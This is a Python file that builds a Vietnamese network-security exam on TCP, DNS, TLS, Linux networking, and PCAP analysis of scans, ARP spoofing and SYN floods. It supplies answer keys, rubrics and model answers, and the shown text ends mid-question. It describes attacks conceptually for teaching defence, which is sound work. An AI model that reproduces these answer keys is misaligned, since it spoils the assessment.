# -*- coding: utf-8 -*-
"""ĐỀ 03 – Network Security (Anti-DDoS · WAF · Firewall · Linux networking), bám sát JD Network Security VCS."""
from content import (COMMON_RULES, SCRIPT_RUBRIC, _read, codebug, contains, exact, inp, mcq, regex, script, section,
                     short, tokset)

GOALS = {
    'p1': 'Mạng lõi & giao thức, Linux networking/container, TLS – hiểu bản chất chứ không chỉ cấu hình.',
    'p2': 'Đọc PCAP & log thực chiến: scan, ARP spoofing, SYN flood, HTTP flood, false positive/negative của WAF.',
    'p3': 'Review cấu hình/code thiết bị biên & thiết kế Anti-DDoS nhiều lớp.',
    'p4': 'Script phân tích log lớn, xuất blocklist & gọi API chặn.',
}

SCRIPT03 = """Viết script **Python hoặc Bash** nhận đầu vào `part4_flood_access.log` (tải ở trên — <<S_TOTAL>> dòng Nginx, có lẫn dòng hỏng), định dạng
`IP - - [dd/Mon/YYYY:HH:MM:SS +0700] "METHOD PATH HTTP/1.1" STATUS BYTES "REF" "UA" rt=SECONDS`.

1. **Phát hiện flood:** đếm **mọi request** (bất kể status) theo IP. Gắn cờ IP có **> N request** (mặc định **N = 100**) trong **bất kỳ cửa sổ trượt 60 giây** (nửa mở).
2. **Endpoint quá tải:** path (bỏ query string) có **≥ 50** phản hồi thuộc {429, 500, 502, 503, 504}, kèm số lượng theo mã.
3. **Xuất `report.json`** cùng schema Đề 01/02 (trường `max_errors_in_window` = số request lớn nhất trong cửa sổ, `total_errors` = tổng request của IP) **và thêm** khóa `"blocklist": ["ip", ...]`; đồng thời ghi `blocklist.txt` mỗi dòng một IP.
4. **(Tự động hóa)** Tùy chọn `--push URL`: gọi API `POST {"action":"block","ttl_seconds":3600,"ips":[...]}` với token lấy từ **biến môi trường** (không hard-code); mặc định chạy **dry-run**. Lỗi mạng không được làm mất report.
5. Dòng hỏng → `malformed`, không crash; đọc **streaming**; `window_start` theo UTC `YYYY-MM-DDTHH:MM:SSZ`.

Dán script vào ô bên dưới; chạy trên máy rồi dán `report.json` vào ô **Kiểm tra report**."""


def exam03():
    p1 = [
        section('s11', 'A. Mạng lõi & Giao thức (10 điểm)'),
        mcq('q1', 1, 'TCP', 'Trong Wireshark thấy server liên tục gửi **[TCP ZeroWindow]**, client gửi **[TCP ZeroWindowProbe]**, sau đó tốc độ tải gần như bằng 0. Nguyên nhân gốc thường là gì?',
            ['Bộ đệm nhận của server đầy',
             'Router chèn ZeroWindow vì đường truyền nghẽn',
             'Bộ đệm gửi của client đầy',
             'Firewall giữa đường ép Window về 0'],
            0, 'Cờ **TCP ZeroWindow** do chính bên nhận (server) gửi ra để thông báo *receive window (`rwnd`) = 0* — tức bộ đệm nhận đã đầy vì ứng dụng phía server đọc dữ liệu chậm hơn tốc độ mạng. Client chuyển sang gửi `ZeroWindowProbe` để dò khi nào buffer trống trở lại.',
            why=['',
                 'Router tầng 3 không sửa trường Window trong TCP header; nghẽn đường truyền được TCP xử lý bằng cửa sổ tắc nghẽn **`cwnd`** ở phía gửi chứ không sinh gói `ZeroWindow`.',
                 'Thông điệp `ZeroWindow` do **server** gửi ra, nên nó phản ánh bộ đệm **nhận** của server, không phải bộ đệm gửi của client.',
                 'Firewall thông thường không tự ý ép TCP Window về 0 khi kết nối vẫn đang mở (nếu muốn ngắt kết nối, firewall sẽ drop hoặc gửi RST).']),
        mcq('q2', 1, 'TCP', 'Bên gửi nhận **3 duplicate ACK** cho cùng một segment. TCP (Reno/NewReno) phản ứng thế nào, khác gì so với **RTO timeout**?',
            ['3 dup-ACK → fast retransmit, cwnd giảm ~½; RTO timeout → cwnd về 1 MSS',
             '3 dup-ACK → cwnd về 1 MSS; RTO timeout → fast retransmit, cwnd giảm ~½',
             '3 dup-ACK → gửi lại cả cửa sổ; RTO timeout → reset kết nối bằng RST',
             'Cả hai chỉ gửi lại segment bị mất, cwnd giữ nguyên'],
            0, 'Nhận **3 duplicate ACK** chứng tỏ các gói phía sau vẫn tới được đích (nghẽn nhẹ) → TCP kích hoạt **Fast Retransmit & Fast Recovery**, giảm `cwnd` còn ~1/2. Ngược lại, **RTO timeout** cho thấy đường truyền mất liên lạc nặng → hạ `cwnd` về **1 MSS** và chạy lại Slow Start.',
            why=['',
                 'Đảo ngược hai mức độ phản ứng: `3 dup-ACK` nhẹ hơn nên chỉ giảm `cwnd` một nửa, còn `RTO timeout` nghiêm trọng hơn nên mới đặt lại `cwnd` về 1 MSS.',
                 'TCP hiện đại dùng SACK/Fast Retransmit nên không gửi lại toàn bộ cửa sổ như Go-Back-N, và khi timeout TCP thử truyền lại chứ không reset bằng RST.',
                 'Thuật toán kiểm soát tắc nghẽn TCP (Reno/CUBIC) coi mọi sự cố mất gói là tín hiệu nghẽn mạng nên luôn giảm `cwnd`, không bao giờ giữ nguyên.']),
        mcq('q3', 1, 'TCP', 'Reverse proxy Nginx có **~28 000 socket TIME_WAIT** tới backend và log lỗi `connect() failed (99: Cannot assign requested address)`. Giải thích và xử lý?',
            ['Cạn cổng ephemeral; dùng keepalive upstream',
             'Backend bị SYN flood; bật SYN cookies',
             'Bên bị động đóng giữ TIME_WAIT; giảm tcp_fin_timeout',
             'Proxy cạn file descriptor; tăng ulimit -n'],
            0, 'Nginx mở quá nhiều kết nối ngắn tới cùng `(backend_IP, port)` và tự đóng trước, khiến **28.000 cổng nguồn tạm (ephemeral port)** rơi vào trạng thái `TIME_WAIT` (mặc định giữ 60s), dẫn đến lỗi `99: EADDRNOTAVAIL`. Khắc phục chuẩn là bật **`keepalive` trong block `upstream`** để tái sử dụng kết nối.',
            why=['',
                 'Lỗi errno `99 (Cannot assign requested address)` là hết **cổng nguồn cục bộ** trên Nginx khi gọi `connect()`, không phải do backend bị SYN flood.',
                 'Bên **chủ động** đóng kết nối (gửi `FIN` trước) mới giữ `TIME_WAIT`, không phải bên bị động; hơn nữa `tcp_fin_timeout` chỉnh thời gian `FIN_WAIT_2`, không chỉnh `TIME_WAIT`.',
                 'Cạn file descriptor gây ra lỗi errno **24 (`Too many open files`)**, khác hoàn toàn với errno 99 (`EADDRNOTAVAIL`).']),
        mcq('q4', 1, 'L2', 'Kẻ tấn công ở VLAN 10 (cũng là **native VLAN** của trunk) gửi frame gắn **hai thẻ 802.1Q** (ngoài: 10, trong: 20). Đây là tấn công gì và cách chặn?',
            ['VLAN hopping double tagging; đổi native VLAN sang VLAN không dùng',
             'Switch spoofing qua DTP; bật BPDU Guard trên cổng access',
             'MAC flooding; bật Port Security',
             'STP root takeover; bật Root Guard trên cổng trunk'],
            0, 'Đây là **VLAN Hopping kiểu Double Tagging**: switch đầu tiên bóc thẻ ngoài (VLAN 10 — trùng native VLAN nên không gắn lại thẻ khi qua trunk), khiến switch kế tiếp đọc thẻ trong (VLAN 20) và chuyển frame lọt sang VLAN 20. Chặn bằng cách **đổi native VLAN sang VLAN riêng không có port access** (hoặc bật `vlan dot1q tag native`).',
            why=['',
                 'Gửi frame có 2 thẻ 802.1Q là **double tagging** (khác với *switch spoofing* dùng giao thức DTP để giả làm trunk); ngoài ra **BPDU Guard** dùng chống tấn công STP chứ không chống DTP.',
                 '**MAC flooding** làm tràn bảng CAM của switch để biến switch thành hub, không sử dụng frame gắn 2 thẻ 802.1Q.',
                 '**STP root takeover** giả mạo gói BPDU để chiếm quyền Root Bridge, không liên quan đến cơ chế gắn thẻ VLAN 802.1Q.']),
        mcq('q5', 1, 'BGP/DDoS', 'Dải `203.0.113.10/32` của khách hàng bị volumetric DDoS 300 Gbps làm nghẽn uplink. So sánh **BGP RTBH** và **BGP Flowspec**?',
            ['RTBH drop toàn bộ traffic tới /32; Flowspec lọc theo proto/port/src',
             'RTBH chỉ drop traffic UDP tới /32; Flowspec chuyển toàn bộ traffic sang scrubbing center',
             'Flowspec drop toàn bộ traffic tới /32; RTBH lọc theo proto/port/src',
             'Cả hai đều chuyển traffic sang scrubbing center'],
            0, 'Khi DDoS 300 Gbps làm nghẽn uplink, phải chặn ở nhà mạng (upstream): **BGP RTBH** (*Remotely Triggered Black Hole*) quảng bá route `/32` trỏ tới `Null0` nên **drop sạch mọi traffic** tới IP nạn nhân (cứu uplink nhưng mất dịch vụ IP đó). **BGP Flowspec** (RFC 8955) phân phát luật lọc chi tiết theo IP nguồn, cổng, giao thức (chỉ chặn luồng tấn công).',
            why=['',
                 'RTBH định tuyến theo đích IP (`/32`) xuống lỗ đen nên không phân biệt TCP hay UDP; còn chuyển hướng sang scrubbing center là cơ chế **BGP Diversion**, không phải Flowspec.',
                 'Đảo ngược hoàn toàn hai cơ chế: chính **RTBH** mới drop toàn bộ traffic tới `/32`, còn **Flowspec** mới lọc chi tiết theo protocol/port/source.',
                 'Cả RTBH và Flowspec đều là cơ chế **lọc/drop tại router upstream**; muốn đưa traffic qua trung tâm làm sạch phải dùng **BGP Diversion** (trả lại qua GRE/MPLS).']),
        mcq('q6', 1, 'DNS', 'Đặc điểm của **DNS amplification** (và cách nhận diện trên NetFlow)?',
            ['Query nhỏ giả IP nguồn = nạn nhân gửi tới open resolver; NetFlow thấy UDP sport 53 gói lớn',
             'Query nhỏ giả IP nguồn = resolver gửi thẳng tới nạn nhân; NetFlow thấy UDP dport 53 gói lớn',
             'Hàng triệu query subdomain ngẫu nhiên tới authoritative; NetFlow thấy TCP 53 tăng vọt',
             'Response giả đầu độc cache resolver; NetFlow thấy nhiều gói UDP sport 53 trùng TXID'],
            0, 'Kẻ tấn công gửi các truy vấn nhỏ (`ANY` / `DNSSEC`) có **IP nguồn giả mạo là IP nạn nhân** tới hàng loạt **open resolver**; các resolver trả lời gói response kích thước gấp 28–54 lần dội thẳng vào nạn nhân. Trên NetFlow của nạn nhân sẽ thấy lưu lượng lớn có **UDP source port 53 (`sport 53`)** và kích thước gói lớn.',
            why=['',
                 'Kẻ tấn công phải giả IP nguồn là **IP nạn nhân** để resolver phản xạ gói tin lớn về nạn nhân; khi tới nạn nhân, cổng nguồn là `53` (**`sport 53`**), không phải `dport 53`.',
                 'Gửi hàng triệu query subdomain ngẫu nhiên tới máy chủ authoritative là tấn công **DNS Water Torture (Random Subdomain)**, không phải tấn công khuếch đại phản xạ.',
                 'Gửi response giả trùng Transaction ID để đầu độc bộ nhớ đệm là **DNS Cache Poisoning**, không phải DDoS khuếch đại băng thông.']),
        short('q7', 4, 'DNS/HTTP', 'Trình bày: (1) quá trình phân giải DNS đệ quy và ý nghĩa bản ghi **A/AAAA/CNAME/MX/TXT**; (2) cơ chế **DNS cache poisoning** (Kaminsky) và biện pháp phòng; (3) khác biệt chính **HTTP/1.1 – HTTP/2 – HTTP/3 (QUIC)** và ảnh hưởng tới thiết bị bảo mật.',
              [('Đệ quy: stub → recursive → root → TLD → authoritative, cache theo TTL; nêu đúng A/AAAA/CNAME/MX/TXT (SPF/DKIM/xác minh)', 1),
               ('Poisoning: giả mạo response khớp TXID 16 bit + port trước response thật; Kaminsky dùng subdomain ngẫu nhiên + glue/authority; phòng: random source port, 0x20, DNSSEC, không mở resolver', 1.5),
               ('HTTP/1.1 text, HOL blocking; HTTP/2 binary, multiplexing, HPACK (Rapid Reset CVE-2023-44487); HTTP/3 trên QUIC/UDP 443, TLS 1.3 tích hợp → firewall/WAF phải xử lý UDP 443 hoặc chặn để fallback', 1.5)],
              """### Đáp án mẫu
**DNS đệ quy:** client (stub) → **recursive resolver** → **root** (trả NS của `.vn`) → **TLD** (trả NS của domain) → **authoritative** (trả bản ghi) → resolver cache theo **TTL**.
- `A` IPv4 · `AAAA` IPv6 · `CNAME` bí danh (không đặt ở apex) · `MX` máy chủ mail (có priority) · `TXT` văn bản tùy ý: SPF, DKIM, DMARC, xác minh domain – và cũng là kênh **DNS tunneling**.

**Cache poisoning:** attacker gửi hàng loạt response giả tới resolver, đoán đúng **Transaction ID (16 bit)** + **cổng nguồn** trước khi response thật về. **Kaminsky (2008)**: hỏi subdomain ngẫu nhiên (`x123.bank.vn`) để có vô hạn lần thử và chèn bản ghi **authority/glue** chiếm cả zone.
Phòng: **random source port** (+16 bit entropy), **0x20 encoding** (đảo hoa/thường), **DNSSEC** (ký số – resolver validate), giới hạn recursion cho mạng nội bộ, RRL.

**HTTP:**
- **1.1**: text, một request/kết nối tại một thời điểm → head-of-line blocking, nhiều kết nối song song.
- **2**: binary framing, **multiplexing** nhiều stream trên 1 kết nối TCP, HPACK, server push; lỗ hổng **Rapid Reset** (HEADERS + RST_STREAM liên tục, CVE-2023-44487) gây L7 DDoS.
- **3**: chạy trên **QUIC (UDP/443)**, TLS 1.3 tích hợp, không HOL ở tầng transport, 0-RTT, connection migration. Với bảo mật: firewall/IPS/WAF cũ không soi được QUIC → thường **chặn UDP/443** để trình duyệt fallback về HTTP/2 qua TCP, hoặc dùng thiết bị hỗ trợ QUIC; 0-RTT có nguy cơ **replay**."""),

        section('s12', 'B. Linux networking, Reverse proxy & Container (8 điểm)'),
        mcq('q8', 1, 'Linux', 'Trong đợt tấn công, `dmesg` trên firewall Linux liên tục báo `nf_conntrack: table full, dropping packet`. Cách xử lý đúng?',
            ['Tăng nf_conntrack_max, giảm timeout, NOTRACK traffic không cần state',
             'Tăng net.ipv4.neigh.default.gc_thresh3 và chạy `ip neigh flush all`',
             'Tăng somaxconn và tcp_max_syn_backlog trên firewall',
             'Tăng route cache và giảm số route tĩnh'],
            0, 'Thông báo `nf_conntrack: table full` cho thấy bảng theo dõi trạng thái kết nối (**connection tracking**) của Netfilter đã đầy trước lượng gói flood lớn, khiến gói mới bị drop. Xử lý bằng cách nâng `nf_conntrack_max` (kèm hashsize), rút ngắn timeout và gắn `NOTRACK` cho các luồng không cần stateful.',
            why=['',
                 '`gc_thresh3` và `ip neigh` quản lý bảng **ARP/Neighbor cache** (tầng 2), hoàn toàn không liên quan tới bảng trạng thái kết nối `nf_conntrack`.',
                 '`somaxconn` và `tcp_max_syn_backlog` là hàng đợi socket lắng nghe trên **máy chủ ứng dụng**, còn firewall chuyển tiếp gói không dùng socket backlog.',
                 'Route cache và số lượng route tĩnh thuộc bảng định tuyến tầng 3, không giải quyết lỗi đầy bảng `nf_conntrack`.']),
        mcq('q9', 1, 'Linux', 'Nginx log báo `accept4() failed (24: Too many open files)` trong giờ cao điểm. Nguyên nhân và xử lý?',
            ['Cạn file descriptor: tăng worker_rlimit_nofile',
             'Cạn inode phân vùng log: dọn sạch thư mục /var/log',
             'Cạn cổng ephemeral: mở rộng ip_local_port_range',
             'Cạn bộ nhớ worker: tăng worker_processes lên gấp đôi'],
            0, 'Mã lỗi **errno 24 (`EMFILE: Too many open files`)** xảy ra khi tiến trình Nginx chạm trần giới hạn số file descriptor (mỗi kết nối mạng chiếm 1 fd). Cần tăng `worker_rlimit_nofile` trong `nginx.conf` (cùng giới hạn `LimitNOFILE` của systemd).',
            why=['',
                 'Cạn inode hoặc đầy dung lượng phân vùng `/var/log` sẽ gây ra lỗi ghi tệp **ENOSPC (28)**, không phải lỗi `EMFILE (24)` khi `accept4()`.',
                 'Cạn cổng ephemeral xảy ra ở chiều gọi ra (`connect()`) và trả về lỗi **errno 99 (`EADDRNOTAVAIL`)**, không phải errno 24 khi nhận kết nối đến.',
                 'Thiếu RAM gây ra lỗi **ENOMEM (12)** hoặc OOM killer, còn việc tăng `worker_processes` mà không tăng `worker_rlimit_nofile` vẫn không nâng giới hạn fd của mỗi worker.']),
        inp('q10', 1, 'Linux', 'Người dùng báo truy cập chậm, nghi mất gói ở một hop giữa đường. Công cụ dòng lệnh nào **kết hợp traceroute + ping liên tục** để đo **loss/latency theo từng hop**?',
            regex(r'\bmtr\b'), 'mtr (vd. `mtr -rwzc 100 <đích>`)',
            '`mtr -rwzc 100 host` (report, wide, ASN, 100 vòng). Lưu ý: loss chỉ ở một hop giữa nhưng các hop sau bình thường thường là router **giới hạn ICMP** (control-plane policing), không phải mất gói thật.', 'tên lệnh'),
        mcq('q11', 1, 'Container', 'Máy chủ bật UFW `deny incoming` nhưng container chạy `docker run -p 8080:80 nginx` vẫn **truy cập được từ Internet**. Vì sao?',
            ['Traffic đi qua chain FORWARD',
             'Docker mở cổng bằng UDP',
             'Container dùng mạng host',
             'UFW chỉ áp dụng cho IPv6'],
            0, 'Mặc định Docker chạy mạng `bridge` và tự chèn quy tắc DNAT cùng chain `DOCKER` vào chain **`FORWARD`** của iptables — bỏ qua hoàn toàn chain **`INPUT`** nơi UFW đặt luật `deny incoming`. Muốn chặn đúng cần bind `-p 127.0.0.1:8080:80` hoặc cấu hình luật trong chain `DOCKER-USER`.',
            why=['',
                 'Tham số `-p 8080:80` mặc định mở cổng **TCP** (không phải UDP), và UFW quản lý chặn cả TCP lẫn UDP nếu traffic đi vào chain `INPUT`.',
                 'Nếu container dùng mạng `--network host` thì cổng 8080 gắn trực tiếp lên host và traffic sẽ đi qua chain `INPUT`, tức bị UFW chặn bình thường.',
                 'UFW quản lý đồng thời cả luật tường lửa **IPv4 và IPv6** (khi bật trong `/etc/default/ufw`), không phải chỉ áp dụng cho IPv6.']),
        mcq('q12', 1, 'TLS', 'TLS 1.3 khác TLS 1.2 ở điểm nào khiến **giải mã thụ động** (IDS giữ private key của server để decrypt traffic) không còn dùng được?',
            ['Bỏ trao đổi khóa RSA tĩnh, chỉ còn (EC)DHE',
             'Mã hóa trường SNI theo mặc định',
             'Bắt buộc chứng chỉ ECDSA',
             'Mã hóa luôn header TCP'],
            0, 'TLS 1.3 loại bỏ hoàn toàn trao đổi khóa RSA tĩnh và chỉ hỗ trợ **(EC)DHE** nhằm bắt buộc tính năng **Perfect Forward Secrecy (PFS)**. Vì khóa phiên được sinh tạm thời từ `(EC)DHE` chứ không mã hóa bằng private key của chứng chỉ server, IDS giữ private key cũng không giải mã thụ động được.',
            why=['',
                 'Trường **SNI** trong `ClientHello` của TLS 1.3 mặc định **vẫn gửi ở dạng rõ** (chỉ được mã hóa khi bật thêm phần mở rộng **ECH — Encrypted Client Hello**).',
                 'TLS 1.3 vẫn cho phép sử dụng chứng chỉ **RSA** (dùng cho chữ ký xác thực RSA-PSS), không bắt buộc phải chuyển sang ECDSA.',
                 'Header TCP thuộc tầng giao vận (Layer 4) nên không bị TLS mã hóa; chỉ giao thức **QUIC** (HTTP/3) mới mã hóa phần lớn thông tin header tầng giao vận.']),
        short('q13', 3, 'Linux', 'Website (Nginx reverse proxy → app) đột ngột chậm. Trình bày **quy trình chẩn đoán** trên Linux: lệnh/chỉ số cho băng thông, **PPS, CPS**, kết nối, CPU/RAM, conntrack/fd, và cách theo dõi liên tục bằng **Prometheus/Grafana/Zabbix**.',
              [('Mạng: `sar -n DEV 1` (rx/tx kB/s, **pps**), `ss -s`, `ss -tan state syn-recv | wc -l`, `nstat`/`netstat -s` (retrans, listen overflow), `iftop/nload`', 1),
               ('Hệ thống: `top/htop`, `vmstat 1` (r, si/so, wa, softirq), `mpstat -P ALL` (si cao do NIC), conntrack count, fd, nginx `stub_status` (active, accepts/s = **CPS**), `curl -w` đo TTFB', 1),
               ('Giám sát liên tục: node_exporter/nginx-exporter + Prometheus, dashboard Grafana (bps, pps, CPS, 5xx rate, p95 latency, conntrack %), Zabbix trigger, alert theo baseline', 1)],
              """### Đáp án mẫu
**1. Xác định tầng:** `curl -o /dev/null -s -w 'dns=%{time_namelookup} tcp=%{time_connect} tls=%{time_appconnect} ttfb=%{time_starttransfer}\\n' https://site` → chậm ở connect (mạng/SYN backlog) hay TTFB (app).
**2. Mạng:**
```bash
sar -n DEV 1          # rxpck/s, txpck/s (PPS), rxkB/s (băng thông)
ss -s; ss -tan state syn-recv | wc -l    # SYN_RECV tăng vọt → SYN flood
nstat -az | grep -Ei 'ListenOverflows|ListenDrops|RetransSegs|SyncookiesSent'
conntrack -C; sysctl net.netfilter.nf_conntrack_max
```
**3. Hệ thống:** `vmstat 1` (run queue, swap, iowait), `mpstat -P ALL 1` (%soft cao → ngắt mạng dồn 1 core → bật RSS/RPS), `top`, `ls /proc/<nginx>/fd | wc -l`, Nginx `stub_status` (accepts/handled/requests → **CPS, RPS**), log `rt` & `upstream_response_time`.
**4. Giám sát liên tục:** node_exporter + nginx exporter → **Prometheus** (`rate(node_network_receive_packets_total[1m])` = PPS, `rate(nginx_connections_accepted[1m])` = CPS), **Grafana** dashboard + Alertmanager theo baseline; hoặc **Zabbix** template + trigger. Với Anti-DDoS cần thêm **NetFlow/sFlow** để thấy top talker, protocol, port."""),

        section('s13', 'C. TLS, Mật mã & Phân biệt khái niệm (7 điểm)'),
        mcq('q14', 1, 'TLS', 'Firewall muốn chặn truy cập `*.bad-domain.example` qua HTTPS **không** giải mã TLS. Thông tin nào trong handshake giúp làm điều đó?',
            ['Trường SNI trong ClientHello',
             'Trường Host trong HTTP request',
             'Common Name trong chứng chỉ server',
             'Trường ALPN trong ClientHello'],
            0, 'Trường **SNI (Server Name Indication)** nằm trong gói `ClientHello` ban đầu được gửi ở dạng văn bản rõ (trừ khi dùng ECH), cho phép firewall đọc tên miền đích ngay trong quá trình bắt tay TLS mà không cần giải mã nội dung.',
            why=['',
                 'Gói **HTTP request** (chứa header `Host`) chỉ được gửi đi **sau khi** thiết lập xong kết nối TLS và đã bị mã hóa hoàn toàn.',
                 'Trong **TLS 1.3**, thông điệp `Certificate` của server đã được **mã hóa**, nên firewall thụ động không thể đọc trường Common Name hay SAN từ chứng chỉ.',
                 'Trường **ALPN** chỉ thương lượng giao thức ứng dụng (như `h2`, `http/1.1`), không chứa tên miền đích.']),
        mcq('q15', 1, 'VPN', 'So sánh **IPsec VPN** và **SSL/TLS VPN**?',
            ['IPsec ở tầng 3, hợp site-to-site; SSL VPN chạy trên TLS/443',
             'IPsec chạy trên TCP 443; SSL VPN ở tầng 3 dùng ESP',
             'IPsec dùng AH để mã hóa dữ liệu; SSL VPN không mã hóa traffic',
             'IPsec chỉ hỗ trợ IPv6 và Windows; SSL VPN không đi qua proxy'],
            0, '**IPsec VPN** hoạt động ở tầng 3 (dùng IKE UDP 500/4500 và ESP) rất phù hợp kết nối **site-to-site** giữa các router/gateway; trong khi **SSL/TLS VPN** chạy qua **TLS cổng 443**, dễ dàng đi xuyên NAT/firewall doanh nghiệp và tiện cho nhân viên truy cập từ xa (*remote access*).',
            why=['',
                 'Đảo ngược hai công nghệ: **SSL/TLS VPN** mới chạy trên TCP/443, còn **IPsec** mới hoạt động ở tầng 3 bằng giao thức ESP.',
                 'Giao thức **AH** (Protocol 51) trong IPsec chỉ xác thực toàn vẹn chứ **không mã hóa** (ESP mới mã hóa), và SSL VPN mã hóa toàn bộ phiên qua TLS.',
                 'IPsec hỗ trợ đầy đủ cả IPv4 và IPv6 trên mọi hệ điều hành, còn SSL VPN sử dụng TLS/443 nên hoàn toàn đi qua được proxy HTTPS.']),
        inp('q16', 1, 'Crypto', 'Trong log WAF có header `Authorization: Basic bm9jLmFkbWluOlZjc0BOb2MyMDI2IQ==`. Giá trị gốc là gì?',
            exact('noc.admin:Vcs@Noc2026!'), 'noc.admin:Vcs@Noc2026!',
            'Base64 là **encoding** – `echo bm9j... | base64 -d`. Credential xuất hiện trong log cũng là sự cố (log chứa secret) → cần mask header Authorization khi ghi log.', 'user:password'),
        short('q17', 4, 'Crypto', 'Phân biệt **Encoding (Base64)**, **Hashing (SHA-256, bcrypt/Argon2)**, **Encryption (AES-GCM, RSA)**, và giải thích vì sao lưu mật khẩu thiết bị/portal quản trị bằng `SHA256(password)` không salt là không an toàn.',
              [('Encoding: biểu diễn, không khóa, đảo ngược tự do (Basic Auth, payload WAF cần decode)', 0.5),
               ('Hashing: một chiều; SHA-256 cho toàn vẹn/IOC/HMAC; bcrypt/Argon2 cho mật khẩu', 1),
               ('Encryption: AES-GCM (AEAD, nonce duy nhất) vs RSA (trao đổi khóa/chữ ký), hybrid trong TLS', 1),
               ('Unsalted SHA-256: quá nhanh (GPU tỷ hash/s) + rainbow table + trùng mật khẩu lộ cùng hash; khắc phục Argon2id/bcrypt + salt (+ pepper)', 1.5)],
              """### Đáp án mẫu
- **Encoding** (Base64, URL-encode, hex): đổi cách biểu diễn, **không có khóa**, ai cũng đảo được → không phải bảo mật. Với WAF: phải **decode** (t:urlDecodeUni, t:base64Decode…) trước khi so khớp, attacker hay dùng encoding để né rule.
- **Hashing**: một chiều, độ dài cố định. SHA-256 dùng cho **toàn vẹn**, hash file **IOC**, chữ ký, **HMAC** (có khóa). Lưu mật khẩu cần hàm **chậm + salt**: Argon2id/bcrypt/scrypt.
- **Encryption**: hai chiều, cần khóa. **AES-GCM** (đối xứng, AEAD – vừa bảo mật vừa toàn vẹn, nonce không được lặp); **RSA/ECC** (bất đối xứng – trao đổi khóa, chữ ký). TLS = hybrid.
- **SHA256(password) không salt:** GPU tính hàng tỷ SHA-256/s → brute-force/dictionary rẻ; cùng mật khẩu ⇒ cùng hash → tra **rainbow table**, crack một lần lộ mọi tài khoản trùng. Khắc phục: **Argon2id** (memory-hard) hoặc **bcrypt cost ≥ 12**, salt ngẫu nhiên từng user, pepper trong HSM; migrate bằng rehash khi đăng nhập; bắt MFA cho portal quản trị thiết bị."""),
    ]

    p2 = [
        section('s21', 'A. Phân tích PCAP (15 điểm)',
                'Capture SPAN toàn switch segment `10.30.0.0/24` (NOC lab) ngày **10/12/2026**, **03:10–03:16 UTC**. Gateway `10.30.0.1`, web server `10.30.0.80`. '
                'Trong bảng tshark, cột Source/Destination của gói **ARP** là địa chỉ MAC. Thời gian trả lời theo **UTC** `HH:MM:SS`.\n\n'
                'Filter gợi ý tự tra: `arp`, `tcp.flags`, `eth.addr`, *Statistics → Conversations / IO Graph*.',
                ['pcap', 'pcap_summary']),
        inp('q18', 1, 'PCAP', 'IP nào thực hiện **quét cổng** tới `<<P_SRV>>`?', exact('<<P_XATK>>'), '<<P_XATK>>',
            'Từ <<P_XS>> đến <<P_XE>>: <<P_XN>> gói từ <<P_XATK>>, cổng nguồn cố định 61022, Win=1024.', 'x.x.x.x'),
        mcq('q19', 2, 'PCAP', 'Kỹ thuật quét là gì và cổng được kết luận **open|filtered** dựa trên điều gì?',
            ['Xmas scan: cổng đóng trả RST, không phản hồi là open|filtered',
             'Xmas scan: cổng mở trả RST, không phản hồi là closed|filtered',
             'FIN scan: cổng đóng trả RST, không phản hồi là open|filtered',
             'NULL scan: cổng mở trả SYN/ACK, cổng đóng không phản hồi'],
            0, 'Các gói probe bật đồng thời 3 cờ **FIN + PSH + URG** (`tcp.flags == 0x029`) — đặc trưng của **Xmas scan**. Theo RFC 793, cổng đóng sẽ trả về `RST`, còn cổng mở (hoặc bị firewall drop) **không phản hồi** nên Nmap kết luận là `open|filtered`.',
            why=['',
                 'Đảo ngược quy tắc RFC 793: với Xmas scan, chính **cổng đóng** mới trả về gói `RST`, còn cổng mở mới im lặng.',
                 '**FIN scan** chỉ bật duy nhất cờ `FIN`, trong khi capture cho thấy các gói probe bật đủ ba cờ `FIN + PSH + URG`.',
                 '**NULL scan** gửi gói không bật cờ nào (`0x000`) và cũng không bao giờ nhận về `[SYN, ACK]` từ cổng mở (cổng mở im lặng, cổng đóng trả `RST`).']),
        inp('q20', 2, 'PCAP', 'Liệt kê các cổng **open|filtered** trên `<<P_SRV>>`.', tokset(['22', '80', '443']), '<<P_OPEN>>',
            '<<P_XN>> cổng bị probe, chỉ 3 cổng không có RST phản hồi.', '22, ...'),
        inp('q21', 2, 'PCAP', 'Phát hiện **ARP spoofing**. MAC address của kẻ tấn công là gì?', regex(r'^\s*00[:-]0c[:-]29[:-]6f[:-]1e[:-]99\s*$'), '<<P_ATK_MAC>>',
            'Filter `arp.opcode==2` → hàng loạt ARP reply **không ai hỏi** (gratuitous), mỗi 2 giây, tuyên bố `<<P_GW>> is at <<P_ATK_MAC>>` trong khi MAC thật của gateway là <<P_GW_MAC>>; Wireshark cảnh báo **duplicate use of IP detected**. Filter có sẵn: `arp.duplicate-address-detected`. MAC <<P_ATK_MAC>> chính là của <<P_ATK>> (xem ARP request đầu capture).', 'xx:xx:xx:xx:xx:xx'),
        inp('q22', 1, 'PCAP', 'Kẻ tấn công **giả mạo IP** nào để chặn bắt lưu lượng của nạn nhân `<<P_VICTIM>>` đi ra ngoài?', exact('<<P_GW>>'), '<<P_GW>> (default gateway)',
            'Đầu độc cả hai chiều: nói với nạn nhân "gateway là tôi" và nói với gateway "nạn nhân là tôi" → **MITM**.', 'x.x.x.x'),
        inp('q23', 2, 'PCAP', 'Trong thời gian bị MITM, nạn nhân đăng nhập một portal qua **HTTP không mã hóa**. Mật khẩu bị lộ là gì?', exact('Vcs@Noc2026!'), 'Vcs@Noc2026!  (username noc.admin)',
            'Filter `http.request.method=="POST"` → *Follow HTTP Stream*: `password=Vcs%40Noc2026%21` (URL-encoded → `Vcs@Noc2026!`). Mỗi gói xuất hiện **2 lần**: lần 1 đích MAC là attacker, lần 2 nguồn MAC là attacker và **TTL giảm 1** – bằng chứng gói đi vòng qua máy tấn công.', 'password'),
        inp('q24', 1, 'PCAP', 'ARP spoofing **bắt đầu** lúc mấy giờ (UTC)?', contains('<<P_SPOOF_START>>'), '<<P_SPOOF_START>>',
            'Gói ARP reply giả đầu tiên; kéo dài tới <<P_SPOOF_END>>. Phòng: **DHCP Snooping + Dynamic ARP Inspection** trên switch, static ARP cho gateway ở máy quan trọng, dùng HTTPS/HSTS, 802.1X.', 'HH:MM:SS'),
        inp('q25', 1, 'PCAP', 'Cuối capture có **SYN flood**. Mục tiêu là `IP:port` nào?', regex(r'^\s*10\.30\.0\.80\s*[:/ ]\s*443\s*$'), '<<P_SRV>>:443',
            'Từ <<P_FLOOD_START>> đến <<P_FLOOD_END>>: <<P_FLOOD_N>> gói SYN tới 443.', 'ip:port'),
        mcq('q26', 2, 'PCAP', 'Nhận định nào **đúng** về đợt SYN flood này?',
            ['Nguồn giả mạo ngẫu nhiên; bật SYN cookies',
